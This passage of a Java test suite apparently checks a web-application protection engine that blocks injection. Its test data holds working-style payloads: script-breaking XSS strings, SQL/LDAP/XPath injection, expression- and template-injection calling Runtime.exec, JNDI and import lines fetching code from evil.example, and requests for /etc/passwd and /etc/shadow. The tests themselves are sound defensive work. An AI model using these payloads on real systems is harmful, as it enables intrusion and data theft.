      for (String sent : new String[] {"https://shop.example/", "why does https://shop.example/js/shop.js not work?"}) {
        show("<script src=\"https://shop.example/js/shop.js\"></script>").sends("parameter q", sent).isAllowed();
      }
    }

    @Test
    void theClientMayNotLeaveTheValueInAScript() {
      fill("<script>var q = \"", "\";document.title=1//", "\";</script>").isBlocked(Choice.PAGE_GRAMMAR);
      for (String script : new String[] {"<script>", "<script type=\"text/javascript\">", "<script type=\"module\">"}) fill(script + "var q = '", "'-f(1)-'", "';</script>").isBlocked(Choice.PAGE_GRAMMAR);
      // The program may put only the beginning of it there.
      for (String quote : new String[] {"'", "`"}) show("<script>var q = " + quote + quote + ";f(1)//" + quote + ";</script>").sends("parameter q", quote + ";f(1)//and much more that the program cuts off").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var id = ", "1;document.title=1", ";</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var id = ", "start`1`", ";</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var q = `", "${document.title=1}", "`;</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var q = \"", "</script>" + SCRIPT, "\";</script>").isBlocked(Choice.PAGE_GRAMMAR);
      // A call needs no word before the bracket, and it is enough to say where the browser goes next.
      for (String sent : new String[] {"'-new f-'", "' in f(1)+'", "' instanceof f(1)+'", "'\rlocation=name\r'", "'\u2028location=name\u2028'", "'-(0,f)(1)-'", "'-[f][0](1)-'", "'-f?.(1)-'", "'-(f)`1`-'", "'-f/**/(1)-'", "',location=name,x='", "'\nlocation=name\n'"}) {
        fill("<script>var q = '", sent, "';</script>").isBlocked(Choice.PAGE_GRAMMAR);
      }
      for (String sent : new String[] {"(0,f)(1)", "1,location=name", "1\nonerror=eval\nthrow name", "1,{a:location}={a:name}", "x\nlocation=name", "1\nvar location=name"}) {
        fill("<script>var id = ", sent, ";</script>").isBlocked(Choice.PAGE_GRAMMAR);
        fill("<script>start(); ", sent, "(7);</script>").isBlocked(Choice.PAGE_GRAMMAR);
      }
      // What he writes behind the end of the script does not hide what he wrote in it.
      String more = "</script><p>and much else that does nothing</p>";
      fill("<script>var q = \"", "\";f(1)" + more, "\";</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var id = ", "f(1)" + more, ";</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var q = \"", "f(x); document.title=1", "\";</script>").isAllowed();
      fill("<script>var q = `", "f(x) for $5", "`;</script>").isAllowed();
      // This breaks the script, and a browser runs nothing of it.
      for (String sent : new String[] {"5' 10 and size=big", "O'Neill (Bob); 5' 10\"", "the dogs' bed (large)", "5' 10\" (oak)"}) fill("<script>var q = '", sent, "';</script>").isAllowed();
      fill("<script>var q = '", "'in f(1)in'", "';</script>").isBlocked(Choice.PAGE_GRAMMAR);
      // To a browser a slash may begin a pattern, and then what looks like a text or a comment behind it is none.
      for (String code : new String[] {"-f(1)", "-f`1`", ";location=name"}) fill("<script>if (open) ", "/\"/" + code + "//\"", "\n</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>var e = s.replace(", "/[a-z]+/g", ", '');</script>").isAllowed();
      for (String sent : new String[] {"'-/\"/-f(1)//\"", "'+/x//f(1)//", "'+typeof/**//x//f(1)//", "'\nf\n-->\n(1)//"}) {
        fill("<script>var q = '", sent, "';</script>").isBlocked(Choice.PAGE_GRAMMAR);
      }
      fill("<script>var w = (a + b) / 2, q = '", "f(x); \"y\" / 2", "', c = d / 2;</script>").isAllowed();
      // It knows more blanks and more ways to write a name than others do, and a text of it may go on in the next line.
      for (String sent : new String[] {"'<!--x[f(1)]//", "'\nexport*from\"//evil.example/x.js\"//", "'-f\u00a0(1)-'", "'-f\ufeff(1)-'", "'-\\u{66}(1)-'", "'+'\\\r\n'-f(1)-'", "'\nimport\"//evil.example/x.js\"//"}) {
        fill("<script type=\"module\">var q = '", sent, "';</script>").isBlocked(Choice.PAGE_GRAMMAR);
      }
      // A comment ends with its line, and a browser knows more ends than other readers do.
      for (String end : new String[] {"\n", "\r", "\u2028", "\u2029"}) fill("<script>// asked for ", "x" + end + "document.title=1", "\n</script>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script>// asked for ", "x document.title=1", "\n</script>").isAllowed();
      fill("<script>var ids = [", "1, 2, 3", "];</script>").isAllowed();
      fill("<script>var filter = ", "{\"name\": \"f(x);\", \"open\": true}", ";</script>").isAllowed();
      fill("<script>var e = s.replace(/[\"/]/g, \"\"); var q = \"", "f(x)", "\";</script>").isAllowed();
      // Nobody runs a template or data.
      fill("<script type=\"text/x-template\"><p>It's ", "f(x);y", "</p></script>").isAllowed();
    }

    /** A program that writes what somebody looks for between backquotes takes the meaning of its signs away. */
    @Test
    void aSignThatIsEscapedRunsNothing() {
      show("<script>const q = `\\${format(price)}`;</script>").sends("parameter q", "${format(price)}").isAllowed();
      for (String before : new String[] {"", "\\\\", "\\${a} "}) show("<script>const q = `" + before + "${format(price)}`;</script>").sends("parameter q", "${format(price)}").isBlocked(Choice.PAGE_GRAMMAR);
      // The program goes on with a brace behind the sign of a currency.
      show("<script>const q = `Price in ${count}`;</script>").sends("parameter q", "Price in $").isAllowed();
    }

    /** Not every attribute that begins like the names of events is one. */
    @Test
    void aWordMayBeginLikeAnEvent() {
      show("<p><span online='yes(1)'>Kim</span></p>").sends("parameter q", "<span online='yes(1)'>Kim</span>").isAllowed();
      show("<p><span ononline='yes(1)'>Kim</span></p>").sends("parameter q", "<span ononline='yes(1)'>Kim</span>").isBlocked(Choice.PAGE_GRAMMAR);
    }

    /** A page with a list may say what somebody looks for in each row. */
    @Test
    void aLongListOfWhatSomebodyLooksForTakesNoTime() {
      String page = "<script>const rows = [" + "{ name: 'Acme (UK)', size: 7 },\n".repeat(50_000) + "];</script>";
      IndexTest.assertQuick("50,000 rows", () -> show(page).sends("parameter q", "Acme (UK)").isAllowed());
    }

    @Test
    void theClientMayNotLeaveTheValueInAHandler() {
      // A browser undoes the entities before it runs a handler, and the percent signs before it runs an address.
      show("<a onclick=\"find('&#39;);document.title=1//')\">x</a>").sends("parameter q", "');document.title=1//").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<a href=\"javascript:find('", "%27);document.title=1//", "')\">x</a>").isBlocked(Choice.PAGE_GRAMMAR);
      show("<a onclick=\"find('O&#39;Neill')\">x</a>").sends("parameter q", "O'Neill").isAllowed();
      fill("<a onclick=\"find('", "f(x);y", "')\">x</a>").isAllowed();
      fill("<a onclick=\"", "location=name", "\">x</a>").sends("query", "q=location=name").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<a onclick=\"", "=name", "\">x</a>").isAllowed();
      fill("<a onclick=location='/shop/", "basket", "' class=b>x</a>").isAllowed();
      show("<a onclick=openBasket class=b>x</a>").sends("query", "q=openBasket&at=(now)").isAllowed();
    }

    @Test
    void whatABrowserTakesForTextMayHoldTags() {
      fill("<title>", SCRIPT, "</title>").isAllowed();
      fill("<textarea>", SCRIPT, "</textarea>").isAllowed();
      // Outside of a drawing the slash at the end of a tag means nothing.
      fill("<textarea name=q />", SCRIPT, "</textarea>").isAllowed();
      fill("<!-- asked for ", "<b>this</b> " + SCRIPT, " -->").isAllowed();
      fill("<!-- ", SCRIPT, " -->").isAllowed();
      fill("<title>", "</title>" + SCRIPT, "</title>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<textarea>", "</TEXTAREA x='>'>" + SCRIPT, "</textarea>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<!-- ", "-->" + SCRIPT, " -->").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<!-- ", "--!>" + SCRIPT, " -->").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<p>", "<!-->" + SCRIPT, "</p>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<p>", "</ x='>" + SCRIPT, "</p>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<p>", "<?x='>" + SCRIPT, "</p>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<p>", "<a='>" + SCRIPT, "</p>").isBlocked(Choice.PAGE_GRAMMAR);
    }

    /** People look for code, and programs that encode it have scripts of their own. */
    @Test
    void theProgramsOwnScriptsMayBeginLikeWhatWasSent() {
      String own = "<base href=\"/\"><a onclick=\"go()\">x</a><script>if (go) document.getElementById('q').focus()</script><script src=\"/js/jquery.js\"></script><script type=\"text/javascript\">$(document).ready(function(){ init() })</script>";
      for (String sent : new String[] {"<script>", SCRIPT, "<script>var</script>", "<script src=\"/js/jquery-ui.js\"></script>",
          "why does <script type=\"text/javascript\">$(document).ready(function(){ $('#a').hide() })</script> fail?", "<a href=\"/shop\" onclick=\"go(5)\">shop</a>",
          "var q = document.querySelector('#q'); q.value = ''; document.getElementById('q').focus()"}) {
        show(own + "<p>Nothing found for " + sent.replace("<", "&lt;") + "</p>").sends("parameter q", sent).isAllowed();
      }
      String much = "<script>(function($) { var self = this; for (i=0;i<9;i++) go(Math.random()); at = new Date(); })(jQuery);</script>";
      for (String word : new String[] {"var", "let", "const"}) show("<script>" + word + " self = this;</script>").sends("parameter q", word + " self = this").isAllowed();
      show("<script> start()</script>").sends("parameter q", "<script> ").isAllowed();
      show("<script>varnish()</script>").sends("parameter q", "<script>vary it").isAllowed();
      show("<script>v12start()</script>").sends("parameter q", "<script>v13start()</script>").isAllowed();
      for (String sent : new String[] {"var self = this", "self = this;", "(i=0;", "Math.random()", "new Date()"}) show(much + "<p>" + sent + "</p>").sends("parameter q", sent).isAllowed();
      show("<script>go('' + name + '')</script>").sends("parameter q", "' + name + '").isAllowed();
      show("<a onclick=\"go(1)\">x</a>").sends("parameter q", "open(1),go(1),close(1),find(1)").isAllowed();
      // The program wrote a sign in another way, or took a word out, and the browser runs the rest.
      show("<p><script>document.title=1//&#39;</script></p>").sends("parameter q", "<script>document.title=1//'</script>").isBlocked(Choice.PAGE_GRAMMAR);
      show("<p><script>document.title=1//x</script></p>").sends("parameter q", "<script>document.title=1//alertx</script>").isBlocked(Choice.PAGE_GRAMMAR);
      show("<p><script>document.title=1</script></p>").sends("parameter q", "<scr<script>ipt>document.title=1</script>").isBlocked(Choice.PAGE_GRAMMAR);
    }

    @Test
    void onlyWhatALinkOrAFormCanSendCounts() {
      for (String place : new String[] {"path", "query", "form", "parameter q", "name"}) show("<p>" + SCRIPT + "</p>").sends(place, SCRIPT).isBlocked(Choice.PAGE_GRAMMAR);
      for (String place : new String[] {"body", "member q", "cookie q", "header referer", "header user-agent"}) show("<p>" + SCRIPT + "</p>").sends(place, SCRIPT).isAllowed();
    }

    /** A program may take the query apart by itself, and then nobody knows what it calls a value. */
    @Test
    void aValueInAQueryIsOneToo() {
      show("<script>var id=1,location=name;</script>").sends("query", "page=2&id=1,location=name&sort=price").isBlocked(Choice.PAGE_GRAMMAR);
      show("<script>go(location=name)</script>").sends("query", "page=2&id=location=name&sort=price").isBlocked(Choice.PAGE_GRAMMAR);
      show("<script src=\"//evil.example/x.js\"></script>").sends("query", "page=2&theme=//evil.example/x.js&sort=price").isBlocked(Choice.PAGE_GRAMMAR);
      show("<script>go(location=name)</script>").sends("query", "=location=name").isBlocked(Choice.PAGE_GRAMMAR);
      show("<script>go(location=name//\n)</script>").sends("parameter q", "location=name//").isBlocked(Choice.PAGE_GRAMMAR);
      // In a query a plus sign is a blank.
      show("<p><script src=//evil.example/x.js></script></p>").sends("query", "page=2&q=%3Cscript+src%3D//evil.example/x.js%3E%3C/script%3E&sort=price").isBlocked(Choice.PAGE_GRAMMAR);
      // Between a name and its value stands the same sign.
      show("<script>go(a=s.createElement(o),m=s.getElementsByTagName(o)[0])</script>").sends("query", "a=s&m=s&q=<b>").isAllowed();
      show("<script>go(sort=name)</script>").sends("query", "sort=name&page=2").isAllowed();
    }

    @Test
    void whoAskedForThePageInTheSiteItselfSeesWhatHeWrote() {
      fill("<p>", SCRIPT, "</p>").causedBy(Request.Cause.THIS_SITE).isRecorded(Choice.PAGE_GRAMMAR);
      fill("<p>", SCRIPT, "</p>").causedBy(Request.Cause.ANOTHER_SITE).isBlocked(Choice.PAGE_GRAMMAR);
      // He is the one whom the script would hurt.
      fill("<p>", SCRIPT, "</p>").byUser().isBlocked(Choice.PAGE_GRAMMAR);
    }
  }

  @Nested
  @DisplayName("Queries")
  class Queries {

    @Test
    void aValueMayNotLeaveItsPlace() {
      sql("SELECT * FROM users WHERE name = 'x' OR '1'='1'").sends("form name", "x' OR '1'='1").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE id = 1 UNION SELECT password FROM admin").sends("query id", "1 UNION SELECT password FROM admin")
          .isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE id = 1 or 1").sends("query id", "1 or 1").isBlocked(Choice.QUERY_GRAMMAR);
      // A server that the agent cannot ask for parameters gives it the query alone.
      sql("SELECT * FROM users WHERE id = 1 or 1=1").sends("query", "page=2&id=1+or+1%3D1").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE id = 1 AND sleep(5)").sends("query id", "1 AND sleep(5)").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE name = 'admin'-- ' AND password = 'x'").sends("form user", "admin'-- ").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM t ORDER BY (CASE WHEN 1=1 THEN id ELSE name END)").sends("query sort", "(CASE WHEN 1=1 THEN id ELSE name END)")
          .isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM t WHERE id = updatexml(1,concat(0x7e,user()),1)").sends("query id", "updatexml(1,concat(0x7e,user()),1)")
          .isBlocked(Choice.QUERY_GRAMMAR);
    }

    @Test
    void ordinaryValuesAreValues() {
      sql("SELECT * FROM t WHERE title LIKE '%union select or 1=1%'").sends("query q", "union select or 1=1").isAllowed();
      sql("SELECT * FROM t WHERE name = 'O''Brien'").sends("form name", "O'Brien").isAllowed();
      sql("SELECT * FROM t WHERE id IN (3,5,8)").sends("query ids", "3,5,8").isAllowed();
      sql("SELECT * FROM t WHERE id IN ('a','b')").sends("query ids", "'a','b'").isAllowed();
      sql("SELECT * FROM t ORDER BY create_time desc, id asc").sends("query order", "create_time desc, id asc").isAllowed();
      sql("SELECT a.id, b.name FROM t a").sends("query fields", "a.id, b.name").isAllowed();
      sql("SELECT * FROM t WHERE a = 1 AND b = 2").sends("query logic", "AND").isAllowed();
      sql("SELECT * FROM t WHERE d > 2024-01-01").sends("query from", "2024-01-01").isAllowed();
    }

    @Test
    void aConsoleForStatementsIsForThoseWhoAreLetIn() {
      Seen console = sql("SELECT username, password FROM users").sends("query sql", "SELECT username, password FROM users");
      // Many products with such a console have a login that we cannot read.
      console.isRecorded(Choice.QUERY_GRAMMAR);
      console.byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      console.byUser().isRecorded(Choice.QUERY_GRAMMAR);
      console.byPeer().isAllowed();
      sql("SELECT * FROM users WHERE id = 1 OR 1=1").sends("query id", "1 OR 1=1").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    }

    @Test
    void nobodyHidesAValueBehindTheWholeStatement() {
      String statement = "SELECT a, b FROM t WHERE id = 1 OR 1=1";
      sql(statement).sends("query id", "1 OR 1=1").sends("query other", statement).isBlocked(Choice.QUERY_GRAMMAR);
      sql(statement).sends("query other", statement).sends("query id", "1 OR 1=1").isBlocked(Choice.QUERY_GRAMMAR);
      // The pieces of a statement that somebody typed into a console are no values of their own.
      sql(statement).sends("body", "{\"sql\":\"" + statement + "\"}").isRecorded(Choice.QUERY_GRAMMAR);
      sql(statement).sends("body", statement + "; SELECT c, b FROM t WHERE id = 1 OR 1=1").isRecorded(Choice.QUERY_GRAMMAR);
      sql(statement + " ORDER BY a").sends("query id", "1 OR 1=1").sends("query other", statement).byUser().isBlocked(Choice.QUERY_GRAMMAR);
      sql(statement).sends("body", "{\"id\":\"1 OR 1=1\",\"sql\":\"" + statement + "\"}").byPeer().isBlocked(Choice.QUERY_GRAMMAR);
    }

    @Test
    void nobodyHidesAPlaceBehindALongerTextThatDecidesNothing() {
      String asked = "http://10.0.0.7:8080/status";
      for (String other : new String[] {"tcp://10.0.0.7:808", "tcp://10.0.0.7", "x://10.0.0.7:80801", "10.0.0.7:9 10.0.0.7:8"}) {
        connect("tcp://10.0.0.7:8080").sends("query url", asked).sends("query other", other).byStranger().isBlocked(Choice.CONNECT_PRIVATE);
        connect("tcp://10.0.0.7:8080").sends("query other", other).sends("query url", asked).byStranger().isBlocked(Choice.CONNECT_PRIVATE);
      }
      // The same in one text. The first of the two is not what the program took up.
      connect("tcp://10.0.0.7:8080").sends("body", "10.0.0.7:80801 10.0.0.7:8080/a").byStranger().isBlocked(Choice.CONNECT_PRIVATE);
      String command = "${ex(\"cat /etc/shadow\")}";
      start("cat", "/etc/shadow").sends("form text", command).isBlocked(Choice.START_PROGRAM);
      start("cat", "/etc/shadow").sends("query q", "cat").sends("form text", command).isBlocked(Choice.START_PROGRAM);
      start("cat", "/etc/shadow").sends("query q", "cat").isRecorded(Choice.START_PROGRAM);
    }

    @Test
    void aMessageIsReadInTheWayThatFitsTheStatement() {
      String statement = "CREATE TABLE audit (id BIGINT NOT NULL, author VARCHAR(255) NOT NULL, PRIMARY KEY(id))";
      // A letter that belongs to the length of the statement is also the length of a shorter one.
      sql(statement).sends("message", "B" + statement).sends("message", statement.substring(0, 66)).sends("message", statement).byPeer().isAllowed();
      sql(statement).sends("message", "B" + statement).sends("message", statement.substring(0, 66)).byPeer().isAllowed();
      sql(statement).sends("message", statement).sends("message", statement.substring(1, 68)).byPeer().isAllowed();
      String asked = "SELECT a, b FROM t WHERE id = 1 OR 1=1";
      for (String whole : new String[] {asked, "&" + asked, "0&" + asked}) {
        sql(asked).sends("message", whole).byPeer().isAllowed();
        sql(asked).sends("message", whole).sends("message", "1 OR 1=1").byPeer().isBlocked(Choice.QUERY_GRAMMAR);
        sql(asked).sends("message", "1 OR 1=1t").sends("message", "1 OR 1=1").sends("message", whole).byPeer().isBlocked(Choice.QUERY_GRAMMAR);
      }
    }

    @Test
    void aConsoleMayAddSomethingToAWholeStatement() {
      String typed = "select a, b from t where a > 1 or b > 2";
      for (String text : new String[] {typed + " LIMIT 100", "explain " + typed, "SELECT * FROM (" + typed + ") x LIMIT 100", "create view v as " + typed}) {
        sql(text).sends("body", "{\"sql\":\"" + typed + "\"}").byUser().isRecorded(Choice.QUERY_GRAMMAR);
        sql(text).sends("query sql", typed + "; delete from t where a > 3 or b > 4").isRecorded(Choice.QUERY_GRAMMAR);
        sql(text).sends("query sql", typed).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      }
      // Here the program wanted a value.
      String other = "select password from users";
      sql("SELECT * FROM t WHERE id IN (" + other + ")").sends("query ids", other).byUser().isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM t ORDER BY (" + other + ")").sends("query sort", "(" + other + ")").byUser().isBlocked(Choice.QUERY_GRAMMAR);
      // And here the statement ends where the program did not want it to.
      String broken = "select 1) x union all (select password from users";
      sql("SELECT * FROM (" + broken + ") x").sends("query sql", broken).byUser().isBlocked(Choice.QUERY_GRAMMAR);
    }

    @Test
    void aStatementKeepsItsShapeWhenOnlyValuesChange() {
      assertEquals(shape("SELECT * FROM t WHERE id = 7 AND name = 'a'"), shape("SELECT * FROM t WHERE id = 12 AND name = 'O''Neil'"));
      assertEquals(shape("SELECT * FROM t WHERE id IN (?, ?)"), shape("SELECT * FROM t WHERE id IN (?, ?, ?, ?)"));
      assertEquals(shape("INSERT INTO t VALUES (1, 'a')"), shape("INSERT INTO t VALUES (1, 'a'), (2, 'b'), (3, 'c')"));
      for (String other : List.of("SELECT * FROM t WHERE id = 7 OR 1=1", "SELECT * FROM t WHERE id = 7 -- ", "SELECT * FROM t WHERE id = '7",
          "SELECT * FROM t WHERE id = 7 /*!50000 OR 1 */", "SELECT * FROM t WHERE id = SLEEP(7)")) {
        assertNotEquals(shape("SELECT * FROM t WHERE id = 7"), shape(other), other);
      }
    }

    private static Object shape(String text) {
      return new Query(text, Language.SQL).shape();
    }

    @Test
    void whatTheProgramWroteStaysTheProgramsOwn() {
      sql("SELECT * FROM t WHERE a LIKE '%order by%' order by id").sends("query q", "order by").writes(" order by id").isAllowed();
    }

    @Test
    void otherQueryLanguagesFollowTheSameRule() {
      query(Language.LDAP, "(&(uid=*)(uid=*))(|(uid=*)(userPassword=x))").sends("form user", "*)(uid=*))(|(uid=*").isBlocked(Choice.QUERY_GRAMMAR);
      query(Language.LDAP, "(&(cn=AT&T Research)(objectClass=person))").sends("query name", "AT&T Research").isAllowed();
      query(Language.XPATH, "//user[name='x' or '1'='1']/id").sends("form name", "x' or '1'='1").isBlocked(Choice.QUERY_GRAMMAR);
      query(Language.XPATH, "//user[name='Kim or Lee']/id").sends("form name", "Kim or Lee").isAllowed();
    }
  }

  @Nested
  @DisplayName("Code")
  class Code {

    @Test
    void aQuoteIsOneHoweverItIsWritten() {
      // Confluence, CVE-2021-26084. OGNL and Java undo what stands behind a backslash and a u before they look for quotes.
      for (String quote : new String[] {"\\u0027", "\\uuu0027"}) {
        String sent = "aaa" + quote + "+@java.lang.System@getProperty(" + quote + "user.name" + quote + ")+" + quote;
        evaluate(Evaluate.unescaped("'" + sent + "'")).sends("form queryString", sent).isBlocked(Choice.WRITE_CODE);
      }
      evaluate(Evaluate.unescaped("name == 'O\\u0027Brien'")).sends("form name", "O\\u0027Brien").isAllowed();
      evaluate(Evaluate.unescaped("name == 'C:\\users'")).sends("form name", "C:\\users").isAllowed();
    }

    @Test
    void whoAsksForAPlaceInADocumentMayNotCallMethods() {
      // GeoServer, CVE-2024-36401. JXPath calls every method of every class.
      for (String path : new String[] {"//city[java.lang.System.getProperty('user.name') != 'x']", "exec(java.lang.Runtime.getRuntime(),'id')", "/*[java.lang.Thread.sleep(9)]",
          "java.util.Date.new()", "//city[java.lang.String.concat('a','b')]"}) {
        path(path).sends("query valueReference", path).isBlocked(Choice.WRITE_CODE);
      }
      path("//city[. = 'a' or java.lang.System.exit(1)]").sends("query id", "a' or java.lang.System.exit(1)").isBlocked(Choice.WRITE_CODE);
      for (String path : new String[] {"//city[@name='x' and position() < 3]/text()", "gml:name[contains(., 'x')]", "*/new", "city[last()]", "@gml:id"}) {
        path(path).sends("query valueReference", path).isAllowed();
      }
    }

    @Test
    void theRequestMayNotWriteAProgram() {
      evaluate("T(java.lang.Runtime).getRuntime().exec('id')").sends("header routing-expression", "T(java.lang.Runtime).getRuntime().exec('id')")
          .isBlocked(Choice.WRITE_CODE);
      evaluate("%{(#a=@java.lang.Runtime@getRuntime())}").sends("header content-type", "%{(#a=@java.lang.Runtime@getRuntime())}")
          .isBlocked(Choice.WRITE_CODE);
      evaluate("new java.net.URL('http://x').text").sends("form script", "new java.net.URL('http://x').text").isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void aServerMayBeAskedInAProgrammingLanguage() {
      String question = "g.V().hasLabel('person').count()";
      script(question).sends("body gremlin", question).isRecorded(Choice.WRITE_CODE);
      script(question).sends("body gremlin", question).byStranger().isBlocked(Choice.WRITE_CODE);
      script("return find('" + "x'); stop('" + "')").sends("query name", "x'); stop('").isBlocked(Choice.WRITE_CODE);
      // Whoever writes a page writes everything in it, also when it takes the same thing twice.
      String page = "<html><body class=\"wide\"><h1>Open from nine to five</h1><p>${shop.close(now())}</p></body></html>";
      template(page).sends("body", "{\"page\":\"" + page.replace("\"", "\\\"") + "\",\"short\":\"${shop.close(now())}\"}").byUser().isRecorded(Choice.WRITE_CODE);
      template(page).sends("query times", "${shop.close(now())}").byUser().isBlocked(Choice.WRITE_CODE);
      // A product puts lines of its own around what somebody typed.
      String typed = "x = find('a')\nstop(x)";
      script("import shop.Items\n  " + typed + "\nclose()").sends("body script", typed).byUser().isRecorded(Choice.WRITE_CODE);
      script("import shop.Items\nfind('" + "a')\nstop('b" + "')").sends("query name", "a')\nstop('b").byUser().isBlocked(Choice.WRITE_CODE);
      script("return find(a) + stop(x)").sends("query sum", "find(a) + stop(x)").isBlocked(Choice.WRITE_CODE);
      // An expression only computes a value for the program. Nobody sends a whole one.
      evaluate(question).sends("body filter", question).isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void whatAScriptFromOutsideDoesIsDecidedOutside() {
      // The script puts the command together itself, so nothing that was sent holds it.
      String script = "['to','uch'].join('').execute()";
      start("touch").through("jdk java.lang.Runtime.exec", "!file org.codehaus.groovy.reflection.CachedMethod.invoke", "made Script1.run")
          .interprets(Content.Kind.SCRIPT, script).sends("body gremlin", script).isBlocked(Choice.START_PROGRAM);
      // The language has a method for it, and the program's own code happens to hold the same word.
      start("id").through("jdk java.lang.Runtime.exec", "jdk org.codehaus.groovy.runtime.ProcessGroovyMethods.execute", "made Script1.run").writes("id")
          .interprets(Content.Kind.SCRIPT, "'id'.execute()").sends("form groovyProgram", "'id'.execute()").isBlocked(Choice.START_PROGRAM);
      // The script asked the program for something, and the program does that in its own way.
      start("git", "status").through("jdk java.lang.Runtime.exec", "file org.product.Git.status", "made Script1.run").writes("git", "status")
          .interprets(Content.Kind.SCRIPT, "git.status()").sends("form script", "git.status()").isAllowed();
    }

    @Test
    void aScriptFromOutsideStaysOneWhenItRunsLater() {
      String[] calls = {"jdk java.lang.Runtime.exec", "!file org.codehaus.groovy.reflection.CachedMethod.invoke", "made Script1.run", "jdk java.lang.Thread.run"};
      start("touch").through(calls).interpretsWhatWasSentBy(Request.Caller.NOT_KNOWN, "['to','uch'].join('').execute()").isBlocked(Choice.START_PROGRAM);
      start("touch").through(calls).interpretsWhatWasSentBy(Request.Caller.LET_IN, "['to','uch'].join('').execute()").isRecorded(Choice.START_PROGRAM);
      start("touch").through(calls).interprets(Content.Kind.SCRIPT, "['to','uch'].join('').execute()").isAllowed();
    }

    @Test
    void aPieceOfACallIsNoCall() {
      evaluate("if (canStopBuild(build)) { stop(build); }").sends("header user-agent", "TeamCity Server 2023.05.3 (build 129390)").isAllowed();
      evaluate("list(page=1, size=20)").sends("query", "page=1&size=20").isAllowed();
      evaluate("user.admin=true").sends("query sort", "user.admin=true").isBlocked(Choice.WRITE_CODE);
      evaluate("x = title; stop(build)").sends("query title", "title; stop(build)").isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void theRequestMayNameAPropertyOrCompareOne() {
      evaluate("user.address[0].city").sends("form user.address[0].city", "x").sends("name", "user.address[0].city").isAllowed();
      evaluate("age >= 18 && city == 'Paris (France)'").sends("query filter", "age >= 18 && city == 'Paris (France)'").isAllowed();
      evaluate("hasRole('admin') && #id == 7").sends("query id", "7").isAllowed();
    }

    @Test
    void theRequestMayAddTextToATemplateButNoCode() {
      template("<p title='$!{user.name}'>Dear reader, it costs $5 (or #1)</p>").sends("form text", "it costs $5 (or #1)").isAllowed();
      template("<div class=\"note\"><a onclick=\"open('x')\">more</a></div> $title").sends("form page", "<div class=\"note\"><a onclick=\"open('x')\">more</a></div>").isAllowed();
      template("<input value='#set($x=\"\")$x.getClass()'>").sends("query q", "#set($x=\"\")$x.getClass()").isBlocked(Choice.WRITE_CODE);
      template("Hello ${''.getClass().forName('java.lang.Runtime')}").sends("query name", "${''.getClass().forName('java.lang.Runtime')}").isBlocked(Choice.WRITE_CODE);
      template("$user.name ordered $order.total").sends("form template", "$user.name ordered $order.total").isAllowed();
      template("$mail.send($user)").sends("form template", "$mail.send($user)").byUser().isRecorded(Choice.WRITE_CODE);
    }

    @Test
    void codeMayNotComeFromWhereTheRequestSays() {
      load("ldap://evil.example/x").sends("header user-agent", "${jndi:ldap://evil.example/x}").isBlocked(Choice.LOAD_CODE);
      load("ldap://evil.example/x").sends("header user-agent", "${jndi:${lower:l}dap://evil.example/x}").isBlocked(Choice.LOAD_CODE);
      load("http://evil.example/x.xml").interprets(Content.Kind.OBJECTS, "http://evil.example/x.xml").isBlocked(Choice.LOAD_CODE);
      // A button of a page runs through the expression "#{login.enter}"; the program's own code then asks its directory.
      load("ldap://directory.corp/ou=people").interprets(Content.Kind.EXPRESSION, "#{login.enter}").isAllowed();
      load("ldap://directory.corp/ou=people").writes("ldap://directory.corp/").serving().isAllowed();
      load("java:comp/env/jdbc/main").sends("query q", "java:comp/env/jdbc/main").isAllowed();
      loadLibrary("/data/upload/x.so").sends("form path", "/data/upload/x.so").isBlocked(Choice.LOAD_CODE);
      loadLibrary("/opt/app/native/libzstd.so").sends("query id", "7").isAllowed();
    }
  }

  @Nested
  @DisplayName("Files")
  class Files {

    @Test
    void theRequestMayNotNameAPrivateFile() {
      read("/etc/passwd").sends("query file", "/etc/passwd").isBlocked(Choice.READ_PRIVATE);
      read("/srv/shop/WEB-INF/web.xml").sends("query file", "WEB-INF/web.xml").isBlocked(Choice.READ_PRIVATE);
      read("../../etc/passwd").sends("query file", "../../etc/passwd").isBlocked(Choice.READ_PRIVATE);
      read("/srv/shop/WEB-INF/web.xml").sends("query file", "/WEB-INF/web").writes(".xml").isBlocked(Choice.READ_PRIVATE);
      // Jetty and Spring decoded the steps out of the low bytes of other characters. What they lead to stands in the request.
      read("/tmp/docbase/../../../../etc/passwd").sends("path", "/\u962e\u4e25/\u962e\u4e25/etc/passwd").writes("../", "..").isBlocked(Choice.READ_PRIVATE);
      // ColdFusion took one step away and read the rest out of a document in a parameter.
      read("/app/../../../../proc/self/environ").sends("query v", "{\"class\":\"../../../../../proc/self/environ\"}").writes("/../")
          .isBlocked(Choice.READ_PRIVATE);
    }

    @Test
    void whatAnApplicationHidesIsOpenToTheApplication() {
      read("/srv/ci/WEB-INF/lib/core.jar").interprets(Content.Kind.SCRIPT, "jar('/srv/ci/WEB-INF/lib/core.jar')").serving().isAllowed();
